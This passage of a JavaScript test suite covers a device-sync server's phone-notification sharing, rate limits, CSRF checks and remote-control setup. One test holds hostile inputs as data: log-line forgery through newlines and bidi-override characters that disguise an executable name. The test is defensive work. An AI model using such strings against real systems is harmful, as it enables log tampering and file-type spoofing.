    assert.equal((await s.req('PUT', '/api/devices/ntdesk00001/settings', { headers: json(phone), body: '{"phoneNotifications":false}' })).status, 204);
    await deskEv.wait('devices', d => d.devices.find(x => x.id === 'ntdesk00001').settings.phoneNotifications === false, 1000);
    after = deskEv.events.slice(before);
    assert.deepEqual(after[0], { event: 'notification-removed', data: { all: true } }, 'first: drop everything shown');
    assert.ok(after.filter(e => e.event === 'devices').every(e => deskShows(e) === false), 'nothing from before the change');
    // Setting the same value again changes nothing: no write.
    await sleep(500);
    before = deskEv.events.length;
    assert.equal((await s.req('PUT', '/api/devices/ntdesk00001/settings', { headers: json(phone), body: '{"phoneNotifications":false}' })).status, 204);
    await sleep(500);
    assert.equal(deskEv.events.length, before, 'no change, no wakeup');
    deskEv.close();
    lapEv.close();
  } finally { await s.stop(); }
});

test('1.5 Notifications reach only the audience, at once on background streams; updates, removals, listing', async () => {
  const { s, phone, desk, laptop, on } = await notifySetup('nt-share');
  try {
    await on(desk);
    const deskEv = await openEvents(s.port, desk, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    const phoneEv = await openEvents(s.port, phone, '/api/events?mode=background');
    for (const e of [deskEv, lapEv, phoneEv]) await e.wait('hello');
    assert.match(deskEv.events[0].data.instance, /^[a-f0-9]{16}$/, 'hello says which server process this is');
    await sleep(400);
    const lapBefore = lapEv.events.length;
    assert.equal((await putNote(s, phone, 'k1', note())).status, 204);
    const n = (await deskEv.wait('notification', d => d.id === 'ntphone0001/k1', 1000)).data;
    assert.deepEqual({ ...n, at: 0 }, {
      id: 'ntphone0001/k1', device: 'ntphone0001', deviceName: 'Robin Phone', app: 'com.whatsapp', appName: 'WhatsApp', icon: null,
      title: 'Mom', text: 'Dinner at 7?', lines: ['Mom: Dinner at 7?'], conversation: 'Family', when: 1790723000000, posted: null,
      silent: false, resent: false, actions: [{ id: 'a0', title: 'Reply', reply: true }, { id: 'a1', title: 'Mark as read' }], at: 0,
    });
    assert.ok(n.at > 0);
    // A re-send (after a restart or a reconnect) says so, with the time the phone posted it: passed on as they are.
    await putNote(s, phone, 'k1', note({ title: 'Mom (2 messages)', posted: 1790722990123.4, resent: true }));
    const resent = (await deskEv.wait('notification', d => d.title === 'Mom (2 messages)', 1000)).data;
    assert.deepEqual([resent.when, resent.posted, resent.resent], [1790723000000, 1790722990123, true]);
    await putNote(s, phone, 'k2', note({ app: 'org.telegram.messenger', appName: 'Telegram', title: 'Group', actions: [] }));
    await deskEv.wait('notification', d => d.id === 'ntphone0001/k2', 1000);
    const listed = await s.req('GET', '/api/phone/notifications', { headers: desk });
    assert.equal(listed.headers['cache-control'], 'no-store', 'content is never cached (WebView2 keeps an HTTP disk cache)');
    const list = listed.json.notifications;
    assert.deepEqual(list.map(x => x.id), ['ntphone0001/k2', 'ntphone0001/k1'], 'newest first; an update replaces');
    assert.equal(list[1].title, 'Mom (2 messages)');
    assert.deepEqual([list[1].posted, list[1].resent, list[0].posted, list[0].resent], [1790722990123, true, null, false]);
    let r = await s.req('GET', '/api/phone/notifications', { headers: laptop });
    assert.equal(r.status, 403);
    assert.equal(r.json.reason, 'off');
    assert.equal((await s.req('GET', '/api/phone/notifications', { headers: phone })).status, 403, 'the phone itself is not in the audience');
    assert.equal((await s.req('DELETE', '/api/phone/notifications/k2', { headers: phone })).status, 204);
    await deskEv.wait('notification-removed', d => d.id === 'ntphone0001/k2', 1000);
    assert.equal((await s.req('DELETE', '/api/phone/notifications/never-was', { headers: phone })).status, 204, 'removing an unknown key is fine');
    assert.equal((await s.req('DELETE', '/api/phone/notifications', { headers: phone })).status, 204);
    await deskEv.wait('notification-removed', d => d.device === 'ntphone0001' && d.all === true, 1000);
    assert.deepEqual((await s.req('GET', '/api/phone/notifications', { headers: desk })).json.notifications, []);
    await sleep(300);
    assert.equal(lapEv.events.length, lapBefore, 'the laptop (not in the audience) got nothing, not even a write');
    assert.ok(!phoneEv.events.some(e => e.event.startsWith('notification')), 'nor did the phone');
    // Off: nothing more, at once.
    await on(desk, false);
    await putNote(s, phone, 'k3', note());
    await sleep(300);
    assert.ok(!deskEv.events.some(e => e.event === 'notification' && e.data.id === 'ntphone0001/k3'));
    assert.match(s.out, /Robin Phone shares notifications with Desktop/);
    assert.match(s.out, /Robin Phone stopped sharing notifications/);
    for (const e of [deskEv, lapEv, phoneEv]) e.close();
  } finally { await s.stop(); }
});

test('1.5 Notification limits: long fields are cut, bad ones refused, 16 KB bodies, about 20 changes a second, 100 per phone', async () => {
  const { s, phone, desk, on } = await notifySetup('nt-limits');
  try {
    await on(desk);
    const lines = Array.from({ length: 12 }, (_, i) => `line ${i} ${'y'.repeat(600)}`);
    const actions = [{ id: 'a', title: 'A'.repeat(60) }, { id: 'b', title: 'B', reply: true }, { id: 'c', title: 'C' }, { id: 'd', title: 'D' }];
    assert.equal((await putNote(s, phone, 'long', note({ title: 'T'.repeat(300), text: 'x'.repeat(5000), lines, actions, conversation: 'C'.repeat(300), extra: 'ignored' }))).status, 204);
    const [n] = (await s.req('GET', '/api/phone/notifications', { headers: desk })).json.notifications;
    assert.equal(n.title.length, 200);
    assert.equal(n.text.length, 4096);
    assert.equal(n.conversation.length, 200);
    assert.equal(n.lines.length, 10, 'the last ten lines');
    assert.match(n.lines[0], /^line 2 /);
    assert.ok(n.lines.every(l => l.length === 500));
    assert.deepEqual(n.actions.map(a => [a.id, a.title.length, a.reply === true]), [['a', 40, false], ['b', 1, true], ['c', 1, false]]);
    assert.equal(n.extra, undefined, 'unknown fields are not kept');
    assert.equal((await putNote(s, phone, 'nullposted', note({ posted: null, resent: false }))).status, 204, 'posted may be null');
    for (const [label, body] of [
      ['no app', note({ app: undefined })], ['app not a package name', note({ app: 'Whats App!' })], ['bad icon', note({ icon: 'xyz' })],
      ['lines not a list', note({ lines: 'x' })], ['title not text', note({ title: 5 })], ['action without id', note({ actions: [{ title: 'x' }] })],
      ['repeated action id', note({ actions: [{ id: 'a', title: 'x' }, { id: 'a', title: 'y' }] })], ['bad when', note({ when: 'now' })],
      ['silent not boolean', note({ silent: 'no' })], ['bad posted', note({ posted: 'yesterday' })], ['negative posted', note({ posted: -1 })],
      ['resent not boolean', note({ resent: 'yes' })], ['resent null', note({ resent: null })],
    ]) {
      assert.equal((await putNote(s, phone, 'bad', body)).status, 400, label);
    }
    assert.equal((await putNote(s, phone, 'k'.repeat(201), note())).status, 400, 'a key over 200 characters');
    assert.equal((await putNote(s, phone, 'sp%20ace', note())).status, 400, 'a key with other characters');
    const big = await putNote(s, phone, 'big', note({ text: 'z'.repeat(17_000) }));
    assert.ok(big.status === 413 || big.status === 'reset', `a body over 16 KB: ${big.status}`);
    await sleep(1100);
    const statuses = await Promise.all(Array.from({ length: 30 }, (_, i) => putNote(s, phone, `burst${i}`, note()).then(r => [r.status, r.headers['retry-after']])));
    assert.ok(statuses.filter(([st]) => st === 204).length <= 21, 'about 20 a second');
    const limited = statuses.find(([st]) => st === 429);
    assert.ok(limited, 'then 429');
    assert.equal(limited[1], '1', 'with Retry-After');
    // At most 100 per phone: the oldest go (with notification-removed).
    const ev = await openEvents(s.port, desk);
    await ev.wait('hello');
    await s.req('DELETE', '/api/phone/notifications', { headers: phone });
    for (let i = 0; i < 105; i++) {
      if (i % 18 === 0) await sleep(1050);
      assert.equal((await putNote(s, phone, `cap${i}`, note({ title: `n${i}` }))).status, 204);
    }
    const all = (await s.req('GET', '/api/phone/notifications', { headers: desk })).json.notifications;
    assert.equal(all.length, 100);
    // (which ones, not their order: two posted in the same millisecond sort either way; CI on Ubuntu, 2026-10-05)
    const kept = new Set(all.map(n => n.id));
    assert.ok([0, 1, 2, 3, 4].every(i => !kept.has('ntphone0001/cap' + i)) && [5, 6, 104].every(i => kept.has('ntphone0001/cap' + i)), 'the five oldest were dropped');
    await waitFor(() => ev.events.filter(e => e.event === 'notification-removed' && /\/cap[0-4]$/.test(e.data.id)).length === 5, 2000);
    ev.close();
  } finally { await s.stop(); }
});

test('1.5 Notifications are dropped after a day (shortened in tests), and a restart leaves none', async () => {
  let { s, phone, desk, on } = await notifySetup('nt-ttl', { env: { BEAM_TEST_NOTE_TTL_MS: '1000' } });
  try {
    await on(desk);
    const ev = await openEvents(s.port, desk);
    const instance = (await ev.wait('hello')).data.instance;
    await putNote(s, phone, 'old', note());
    await sleep(1200);
    assert.deepEqual((await s.req('GET', '/api/phone/notifications', { headers: desk })).json.notifications, [], 'gone after the time limit');
    await ev.wait('notification-removed', d => d.id === 'ntphone0001/old', 1000);
    ev.close();
    await putNote(s, phone, 'fresh', note());
    assert.equal((await s.req('GET', '/api/phone/notifications', { headers: desk })).json.notifications.length, 1);
    await s.req('POST', '/api/admin/shutdown', { headers: { Authorization: `Bearer ${s.key}` } });
    await s.exited;
    s = await startServer('nt-ttl', 8791, { keep: true, env: { BEAM_TEST_NOTE_TTL_MS: '1000' } });
    assert.deepEqual((await s.req('GET', '/api/phone/notifications', { headers: desk })).json.notifications, [], 'a restart leaves nothing');
    const ev2 = await openEvents(s.port, desk);
    assert.notEqual((await ev2.wait('hello')).data.instance, instance, 'and says so with a new instance');
    ev2.close();
  } finally { await s.stop(); }
});

test('1.5 Icons: stored under their SHA-256 (checked), PNG only, 32 KB, cached immutable, at most 300 kept', async () => {
  const { s, phone, desk } = await notifySetup('nt-icons');
  try {
    const icon = png(1);
    const hash = sha256(icon);
    assert.equal((await s.req('HEAD', `/api/phone/icons/${hash}`, { headers: phone })).status, 404, 'the phone asks first');
    assert.equal((await s.req('PUT', `/api/phone/icons/${hash}`, { headers: { ...phone, 'Content-Type': 'image/png' }, body: icon })).status, 204);
    const got = await s.req('GET', `/api/phone/icons/${hash}`, { headers: desk, raw: true });
    assert.equal(got.status, 200);
    assert.equal(got.headers['content-type'], 'image/png');
    assert.equal(got.headers['cache-control'], 'private, max-age=31536000, immutable');
    assert.equal(Buffer.compare(got.body, icon), 0);
    assert.equal((await s.req('HEAD', `/api/phone/icons/${hash}`, { headers: desk })).status, 200);
    assert.equal((await s.req('PUT', `/api/phone/icons/${sha256(png(2))}`, { headers: { ...phone, 'Content-Type': 'image/png' }, body: icon })).status, 400, 'hash must match');
    const notPng = Buffer.from('GIF89a not a png at all');
    assert.equal((await s.req('PUT', `/api/phone/icons/${sha256(notPng)}`, { headers: { ...phone, 'Content-Type': 'image/png' }, body: notPng })).status, 400, 'PNG only');
    assert.equal((await s.req('PUT', `/api/phone/icons/${hash}`, { headers: { ...phone, 'Content-Type': 'image/jpeg' }, body: icon })).status, 415);
    const huge = png(3, 33 * 1024);
    const tooBig = await s.req('PUT', `/api/phone/icons/${sha256(huge)}`, { headers: { ...phone, 'Content-Type': 'image/png' }, body: huge });
    assert.ok(tooBig.status === 413 || tooBig.status === 'reset', `over 32 KB: ${tooBig.status}`);
    assert.equal((await s.req('GET', `/api/phone/icons/${'0'.repeat(64)}`, { headers: desk })).status, 404);
    assert.equal((await s.req('GET', `/api/phone/icons/${hash}`)).status, 401, 'signed-in devices only');
    for (let i = 10; i < 311; i++) {
      const b = png(i);
      await s.req('PUT', `/api/phone/icons/${sha256(b)}`, { headers: { ...phone, 'Content-Type': 'image/png' }, body: b });
    }
    assert.equal((await s.req('GET', `/api/phone/icons/${sha256(png(10))}`, { headers: desk })).status, 404, 'the least recently used went');
    assert.equal((await s.req('GET', `/api/phone/icons/${sha256(png(310))}`, { headers: desk })).status, 200);
  } finally { await s.stop(); }
});

test('1.5 Requests from a PC: reply, action, dismiss and bulk go to the phone only, its answer to the asker only; errors and timeout', async () => {
  const { s, K, phone, desk, laptop, on } = await notifySetup('nt-requests');
  try {
    await on(desk);
    const browser = app(K, 'ntbrowse001', 'Browser', 'web', from('100.64.87.4'));
    await s.req('GET', '/api/me', { headers: browser });
    await on(browser);
    const phoneEv = await openEvents(s.port, phone, '/api/events?mode=background');
    const deskEv = await openEvents(s.port, desk, '/api/events?mode=background');
    const browserEv = await openEvents(s.port, browser, '/api/events?mode=background');
    for (const e of [phoneEv, deskEv, browserEv]) await e.wait('hello');
    for (const k of ['k1', 'k2', 'k3']) await putNote(s, phone, k, note());
    const ask = (route, body, h = desk) => s.req('POST', `/api/phone/notifications/${route}`, { headers: json(h), body: JSON.stringify(body) });
    // Reply
    let r = await ask('ntphone0001/k1/reply', { action: 'a0', text: 'On my way' });
    assert.equal(r.status, 202);
    assert.equal(r.headers['cache-control'], 'no-store');
    const rid = r.json.request;
    assert.match(rid, /^[a-f0-9]{16}$/);
    const asked = (await phoneEv.wait('notification-request', d => d.request === rid, 1000)).data;
    assert.deepEqual(asked, { request: rid, kind: 'reply', keys: ['k1'], action: 'a0', text: 'On my way', from: 'ntdesk00001', by: 'Desktop' });
    assert.ok(!browserEv.events.some(e => e.event === 'notification-request'), 'only the phone gets the request');
    assert.equal((await s.req('POST', `/api/phone/requests/${rid}`, { headers: json(desk), body: '{"ok":true}' })).status, 404, 'only the phone answers');
    const answered = await s.req('POST', `/api/phone/requests/${rid}`, { headers: json(phone), body: '{"ok":true}' });
    assert.deepEqual([answered.status, answered.headers['cache-control']], [204, 'no-store']);
    assert.deepEqual((await deskEv.wait('notification-request-done', d => d.request === rid, 1000)).data, { request: rid, ok: true });
    assert.ok(!browserEv.events.some(e => e.event === 'notification-request-done'), 'only the asker hears the answer');
    assert.equal((await s.req('POST', `/api/phone/requests/${rid}`, { headers: json(phone), body: '{"ok":true}' })).status, 404, 'answered once');
    // Action (URL-encoded id works too), failing on the phone
    r = await ask('ntphone0001%2Fk2/action', { action: 'a1' });
    assert.equal(r.status, 202);
    const rid2 = r.json.request;
    assert.equal((await phoneEv.wait('notification-request', d => d.request === rid2, 1000)).data.kind, 'action');
    await s.req('POST', `/api/phone/requests/${rid2}`, { headers: json(phone), body: '{"ok":false,"error":"Open it on the phone"}' });
    assert.deepEqual((await deskEv.wait('notification-request-done', d => d.request === rid2, 1000)).data, { request: rid2, ok: false, error: 'Open it on the phone' });
    // Dismiss one, then bulk
    r = await ask('ntphone0001/k3/dismiss', {}, browser);
    assert.equal(r.status, 202);
    assert.deepEqual((await phoneEv.wait('notification-request', d => d.request === r.json.request, 1000)).data.keys, ['k3']);
    r = await ask('dismiss', { ids: ['ntphone0001/k1', 'ntphone0001/k2', 'ntphone0001/gone'] });
    assert.equal(r.status, 202);
    const bulk = (await phoneEv.wait('notification-request', d => d.request === r.json.request, 1000)).data;
    assert.deepEqual([bulk.kind, bulk.keys], ['dismiss', ['k1', 'k2']], 'only the ones that still exist');
    // No answer within the time limit (1.5 s in tests): "timeout"
    await sleep(1700);
    assert.deepEqual((await deskEv.wait('notification-request-done', d => d.request === r.json.request, 1000)).data, { request: r.json.request, ok: false, error: 'timeout' });
    assert.equal((await s.req('POST', `/api/phone/requests/${r.json.request}`, { headers: json(phone), body: '{"ok":true}' })).status, 404, 'too late');
    // Errors
    r = await ask('ntphone0001/k1/reply', { action: 'a0', text: 'hi' }, laptop);
    assert.deepEqual([r.status, r.json.reason, r.headers['cache-control']], [403, 'off', 'no-store'], 'not in the audience');
    assert.equal((await ask('ntphone0001/nope/reply', { action: 'a0', text: 'hi' })).status, 404, 'gone');
    assert.equal((await ask('ntphone0001/k1/reply', { action: 'a1', text: 'hi' })).status, 400, 'not a reply action');
    assert.equal((await ask('ntphone0001/k1/reply', { action: 'a0', text: '  ' })).status, 400, 'empty reply');
    assert.equal((await ask('ntphone0001/k1/reply', { action: 'a0', text: 'x'.repeat(4097) })).status, 400, 'reply over 4096 characters');
    assert.equal((await ask('ntphone0001/k1/action', { action: 'a0' })).status, 400, 'replies use /reply');
    assert.equal((await ask('dismiss', { ids: [] })).status, 400);
    assert.equal((await ask('dismiss', { ids: Array.from({ length: 101 }, (_, i) => `ntphone0001/x${i}`) })).status, 400);
    assert.equal((await ask('dismiss', { ids: ['ntphone0001/k1', 'otherphone01/k1'] })).status, 400, 'one phone at a time');
    phoneEv.close();
    await sleep(300);
    r = await ask('ntphone0001/k1/dismiss', {});
    assert.deepEqual([r.status, r.json.reason], [409, 'offline'], 'the phone has no event stream');
    assert.match(s.out, /Desktop replied to a WhatsApp notification on Robin Phone/);
    deskEv.close();
    browserEv.close();
  } finally { await s.stop(); }
});

test('1.5 Requests from PCs are limited (about 5 a second per device, 20 waiting per phone); the log sums up a flood', async () => {
  const { s, K, phone, desk, laptop, on } = await notifySetup('nt-flood');
  try {
    const third = app(K, 'ntthird0001', 'Third PC', 'windows', from('100.64.87.5'));
    await s.req('GET', '/api/me', { headers: third });
    for (const h of [desk, laptop, third]) await on(h);
    const phoneEv = await openEvents(s.port, phone, '/api/events?mode=background');
    await phoneEv.wait('hello');
    assert.equal((await putNote(s, phone, 'k1', note())).status, 204);
    const reply = (h, text) => s.req('POST', '/api/phone/notifications/ntphone0001/k1/reply', { headers: json(h), body: JSON.stringify({ action: 'a0', text }) });
    const asked = () => phoneEv.events.filter(e => e.event === 'notification-request');
    // One PC sends 30 replies at once: ten reach the phone, the rest get 429 with Retry-After.
    const statuses = await Promise.all(Array.from({ length: 30 }, (_, i) => reply(desk, `r${i}`).then(r => [r.status, r.headers['retry-after'], r.headers['cache-control']])));
    assert.equal(statuses.filter(([st]) => st === 202).length, 10, 'ten at once');
    const limited = statuses.filter(([st]) => st === 429);
    assert.equal(limited.length, 20);
    assert.ok(limited.every(([, ra, cc]) => Number(ra) >= 1 && Number(ra) <= 2 && cc === 'no-store'), `Retry-After: ${limited[0][1]}`);
    await waitFor(() => asked().length === 10, 1000);
    // At most 20 wait for one phone: the laptop's ten fill it up, and a third PC is turned away (busy) until one is answered.
    const lap = await Promise.all(Array.from({ length: 10 }, (_, i) => reply(laptop, `l${i}`).then(r => r.status)));
    assert.deepEqual(lap, Array(10).fill(202));
    let r = await reply(third, 'one more');
    assert.deepEqual([r.status, r.json.reason, Number(r.headers['retry-after']) >= 1], [429, 'busy', true], 'twenty already wait for the phone');
    assert.equal((await s.req('POST', `/api/phone/requests/${asked()[0].data.request}`, { headers: json(phone), body: '{"ok":true}' })).status, 204);
    r = await reply(third, 'one more');
    assert.equal(r.status, 202, 'room again after an answer');
    await sleep(100);
    assert.equal(asked().length, 21, 'the phone was asked 21 times in all, not 42');
    // The log: per device, one line for its first reply and one summing up the rest (after the minute, 1 s in tests).
    // The rest time out (1.5 s in tests): summed up the same way.
    await sleep(3500);
    const lines = s.out.split('\n');
    const count = re => lines.filter(l => re.test(l)).length;
    assert.equal(count(/Desktop replied to a WhatsApp notification on Robin Phone/), 1);
    assert.equal(count(/Desktop sent Robin Phone 9 more replies in the last minute/), 1);
    assert.equal(count(/Laptop sent Robin Phone 9 more replies in the last minute/), 1);
    assert.equal(count(/Third PC replied to a WhatsApp notification on Robin Phone/), 1);
    assert.ok(count(/didn't answer/) <= 5, `timeouts summed up too: ${count(/didn't answer/)} lines`);
    assert.equal(count(/Robin Phone didn't answer 8 more of Desktop's requests in time/), 1);
    phoneEv.close();
  } finally { await s.stop(); }
});

test('1.5 Text from the phone: bidi controls go everywhere; app names and action titles are one clean line (no forged log lines)', async () => {
  const { s, phone, desk, on } = await notifySetup('nt-text');
  try {
    await on(desk);
    const phoneEv = await openEvents(s.port, phone);
    const deskEv = await openEvents(s.port, desk);
    for (const e of [phoneEv, deskEv]) await e.wait('hello');
    const RLO = '\u202e', LRI = '\u2066', PDI = '\u2069', RLM = '\u200f';
    const forged = '2026-10-01T00:00:00.000Z INFO  Desktop removed every device';
    assert.equal((await putNote(s, phone, 'k1', note({
      appName: ` Chat\n${forged}\r\n${RLO}gpj.exe\u0085 `,
      title: `Mom${RLO}\nand Dad\t!`,
      text: `Line one${RLO}\r\nLine two\u2028three\u0007\tend`,
      lines: [`${LRI}Mom${PDI}: hi${RLM}\nthere`],
      conversation: `Fam${RLO}ily\nchat`,
      actions: [{ id: 'a0', title: `Re${RLO}ply\n${forged}`, reply: true }],
    }))).status, 204);
    const [n] = (await s.req('GET', '/api/phone/notifications', { headers: desk })).json.notifications;
    assert.equal(n.appName, `Chat ${forged} gpj.exe`, 'one line, no bidi or other control characters');
    assert.equal(n.title, 'Mom and Dad !', 'one line');
    assert.equal(n.text, 'Line one\nLine two\nthree\tend', 'line breaks and tabs stay in the text');
    assert.deepEqual(n.lines, [`Mom: hi${RLM}\nthere`], 'isolates go; marks and line breaks stay');
    assert.equal(n.conversation, 'Family chat');
    assert.equal(n.actions[0].title, `Reply ${forged}`.slice(0, 40));
    const r = await s.req('POST', '/api/phone/notifications/ntphone0001/k1/reply', { headers: json(desk), body: JSON.stringify({ action: 'a0', text: 'ok' }) });
    assert.equal(r.status, 202);
    await phoneEv.wait('notification-request', d => d.request === r.json.request, 1000);
    // The phone's error text, shown on the PC: one clean line too.
    await s.req('POST', `/api/phone/requests/${r.json.request}`, { headers: json(phone), body: JSON.stringify({ ok: false, error: `No${RLO}pe\nsecond line` }) });
    assert.equal((await deskEv.wait('notification-request-done', d => d.request === r.json.request, 1000)).data.error, 'Nope second line');
    await sleep(200);
    const lines = s.out.split('\n');
    assert.ok(lines.some(l => l.includes(`Desktop replied to a Chat ${forged} gpj.exe notification on Robin Phone`)), 'the app name stays on its line');
    assert.ok(lines.some(l => l.includes(`Robin Phone couldn't do what Desktop asked (reply, Chat ${forged} gpj.exe)`)));
    assert.ok(!lines.some(l => l.includes('Desktop removed every device') && !/replied to a|couldn't do what/.test(l)), 'no forged line');
    assert.ok(![RLO, LRI, PDI].some(c => s.out.includes(c)), 'no bidi controls in the log');
    phoneEv.close();
    deskEv.close();
  } finally { await s.stop(); }
});

test('1.5 Phone notification changes from a browser need same-origin proof (CSRF)', async () => {
  const { s, K, phone, on } = await notifySetup('nt-csrf');
  try {
    const login = await post(s, '/api/login', { secret: K }, { ...sameOrigin, ...from('100.64.87.9'), Cookie: 'beam_device_id=ntcookie001' });
    const page = { ...cookie(cookieValue(login), 'ntcookie001'), 'X-Beam-Platform': 'web', ...from('100.64.87.9') };
    await s.req('GET', '/api/me', { headers: page });
    assert.equal((await s.req('PUT', '/api/devices/me/settings', { headers: { ...page, 'Content-Type': 'application/json', Origin: 'https://elsewhere.example' }, body: '{"phoneNotifications":true}' })).status, 403);
    assert.equal((await s.req('PUT', '/api/devices/me/settings', { headers: { ...page, ...sameOrigin, 'Content-Type': 'application/json' }, body: '{"phoneNotifications":true}' })).status, 204);
    await putNote(s, phone, 'k1', note());
    await openEvents(s.port, phone).then(e => e.wait('hello'));
    const cross = await s.req('POST', '/api/phone/notifications/ntphone0001/k1/dismiss', { headers: { ...page, 'Content-Type': 'application/json', Origin: 'https://elsewhere.example' }, body: '{}' });
    assert.deepEqual([cross.status, cross.json.reason], [403, 'csrf']);
    assert.equal((await s.req('POST', '/api/phone/notifications/ntphone0001/k1/dismiss', { headers: { ...page, ...sameOrigin, 'Content-Type': 'application/json' }, body: '{}' })).status, 202);
    void on;
  } finally { await s.stop(); }
});

test('1.5 Notification content never reaches the disk or the log', async () => {
  const marks = ['ZQTITLE7731', 'ZQTEXT8842', 'ZQLINE9953', 'ZQCONV1064', 'ZQREPLY2175', 'ZQACTION3286', 'ZQERROR4397'];
  let { s, phone, desk, on } = await notifySetup('nt-private');
  try {
    await on(desk);
    const phoneEv = await openEvents(s.port, phone);
    const deskEv = await openEvents(s.port, desk);
    for (const e of [phoneEv, deskEv]) await e.wait('hello');
    const body = note({ title: marks[0], text: marks[1], lines: [marks[2]], conversation: marks[3], actions: [{ id: 'a0', title: 'Reply', reply: true }, { id: 'a1', title: marks[5] }] });
    await putNote(s, phone, 'secret1', body);
    await putNote(s, phone, 'secret1', { ...body, text: `${marks[1]} updated` });
    await putNote(s, phone, 'secret2', body);
    await deskEv.wait('notification', d => d.id === 'ntphone0001/secret2');
    assert.ok((await s.req('GET', '/api/phone/notifications', { headers: desk })).body.includes(marks[0]), 'the content does reach the audience');
    let r = await s.req('POST', '/api/phone/notifications/ntphone0001/secret1/reply', { headers: json(desk), body: JSON.stringify({ action: 'a0', text: marks[4] }) });
    await s.req('POST', `/api/phone/requests/${r.json.request}`, { headers: json(phone), body: JSON.stringify({ ok: false, error: marks[6] }) });
    r = await s.req('POST', '/api/phone/notifications/ntphone0001/secret2/action', { headers: json(desk), body: '{"action":"a1"}' });
    await s.req('POST', `/api/phone/requests/${r.json.request}`, { headers: json(phone), body: '{"ok":true}' });
    await s.req('POST', '/api/phone/notifications/dismiss', { headers: json(desk), body: JSON.stringify({ ids: ['ntphone0001/secret1', 'ntphone0001/secret2'] }) });
    await s.req('GET', '/api/metrics', { headers: desk });
    await s.req('DELETE', '/api/phone/notifications/secret1', { headers: phone });
    await sleep(1800); // the bulk dismiss times out (and is logged)
    phoneEv.close();
    deskEv.close();
    await s.req('POST', '/api/admin/shutdown', { headers: { Authorization: `Bearer ${s.key}` } });
    await s.exited;
    const files = [];
    const walk = dir => { for (const e of fs.readdirSync(dir, { withFileTypes: true })) (e.isDirectory() ? walk(path.join(dir, e.name)) : files.push(path.join(dir, e.name))); };
    walk(s.dir);
    assert.ok(files.some(f => /server\.log$/.test(f)) && files.some(f => /devices\.json$/.test(f)), 'the log and the state files were checked');
    for (const f of files) {
      const text = fs.readFileSync(f).toString('utf8');
      for (const m of marks) assert.ok(!text.includes(m), `${m} found in ${path.relative(s.dir, f)}`);
    }
    for (const m of marks) assert.ok(!s.out.includes(m), `${m} in the server's output`);
    assert.match(s.out, /Desktop replied to a WhatsApp notification/, 'the activity log still says what happened');
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- 1.6 remote control

// A fake tailnet: Robin's machines, each with an IPv4 and an IPv6 address; Mallory's machine (not an owner); the
// server is 100.64.91.100. 100.64.91.11 is the desk's Tailscale node at a new address (the same StableID).
const RC_NET = {
  pc: { ip4: '100.64.91.1', ip6: 'fd7a:115c:a1e0::5b01', node: 'desk', id: 'nDESK' },
  laptop: { ip4: '100.64.91.2', ip6: 'fd7a:115c:a1e0::5b02', node: 'robin-laptop', id: 'nLAPTOP' },
  phone: { ip4: '100.64.91.3', ip6: 'fd7a:115c:a1e0::5b03', node: 'pixel', id: 'nPIXEL' },
  other: { ip4: '100.64.91.4', ip6: 'fd7a:115c:a1e0::5b04', node: 'other-pc', id: 'nOTHER' },
  fresh: { ip4: '100.64.91.5', ip6: 'fd7a:115c:a1e0::5b05', node: 'new-laptop', id: 'nFRESH' },
  mallory: { ip4: '100.64.91.6', ip6: 'fd7a:115c:a1e0::5b06', node: 'mallory-pc', id: 'nMALLORY', login: 'mallory@example.com' },
  shop: { ip4: '100.64.91.20', ip6: 'fd7a:115c:a1e0::5b14', node: 'shop-desktop', id: 'nSHOP' },
};
const deviceKey = () => crypto.randomBytes(32).toString('base64url');
const RC_USER = 'robin@example.com';
const RC_PROFILE = { pc: 'a1a1a1a1a1a1a1a1', laptop: 'b2b2b2b2b2b2b2b2', phone: 'c3c3c3c3c3c3c3c3', other: 'd4d4d4d4d4d4d4d4' };

// A scratch server with that tailnet, a PC (Beam 1.6 for Windows), a laptop, a phone and another PC.
async function rcSetup(name, { env = {}, tailnet = true } = {}) {
  const whois = {};
  for (const m of Object.values(RC_NET)) for (const ip of [m.ip4, m.ip6]) whois[ip] = { login: m.login || RC_USER, node: m.node, stableId: m.id, ips: [m.ip4, m.ip6] };
  whois['100.64.91.11'] = { login: RC_USER, node: 'desk', stableId: 'nDESK', ips: ['100.64.91.11', RC_NET.pc.ip6] };
  const ts = tailnet ? await fakeTailscale({
    self: ['100.64.91.100', 'fd7a:115c:a1e0::5b64'],
    peers: Object.values(RC_NET).map(m => ({ name: m.node, ips: [m.ip4, m.ip6], user: m.login || RC_USER })),
    whois,
  }) : null;
  const t = { ts, env: { ...(ts && { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket }), ...env } };
  t.s = await startServer(name, 8791, { env: t.env });
  t.K = t.s.key;
  const v16 = { 'X-Beam-App-Version': '1.6.0' };
  t.pc = app(t.K, 'rcdesk00001', 'Desktop', 'windows', { ...from(RC_NET.pc.ip4), ...v16, 'X-Beam-Profile': RC_PROFILE.pc });
  t.laptop = app(t.K, 'rclaptop001', 'Robin Laptop', 'windows', { ...from(RC_NET.laptop.ip4), ...v16, 'X-Beam-Profile': RC_PROFILE.laptop });
  t.phone = app(t.K, 'rcphone0001', 'Pixel', 'android', { ...from(RC_NET.phone.ip6), ...v16, 'X-Beam-Profile': RC_PROFILE.phone });
  t.other = app(t.K, 'rcother0001', 'Other PC', 'windows', { ...from(RC_NET.other.ip4), ...v16, 'X-Beam-Profile': RC_PROFILE.other });
  for (const h of [t.pc, t.laptop, t.phone, t.other]) await t.s.req('GET', '/api/me', { headers: h });
  t.status = (h, body) => t.s.req('PUT', '/api/devices/me/status', { headers: json(h), body: JSON.stringify(body) });
  t.rc = (method, route, h, body) => t.s.req(method, `/api/rc/${route}`, { headers: json(h), ...(body !== undefined && { body: JSON.stringify(body) }) });
  t.start = (h, device = 'rcdesk00001') => t.rc('POST', 'sessions', h, { device });
  t.stop = async () => { await t.s.stop(); await t.ts?.close(); };
  return t;
}

test('1.6 Remote control: PCs report their switch and lock; can.remoteControl needs Windows, app 1.6+, the switch on, unlocked', async () => {
  const t = await rcSetup('rc-can', { tailnet: false });
  try {
    const { s, pc, phone, status } = t;
    const dev = async id => (await s.req('GET', '/api/devices', { headers: t.laptop })).json.devices.find(d => d.id === id);
    assert.equal((await dev('rcdesk00001')).can.remoteControl, false, 'off until the PC says otherwise');
    assert.equal((await status(pc, { remoteControl: 'yes' })).status, 400);
    assert.equal((await status(pc, { locked: 1 })).status, 400);
    assert.equal((await status(pc, { remoteControl: true, locked: false })).status, 204);
    let d = await dev('rcdesk00001');
    assert.deepEqual([d.can.remoteControl, d.status.remoteControl, d.status.locked], [true, true, false]);
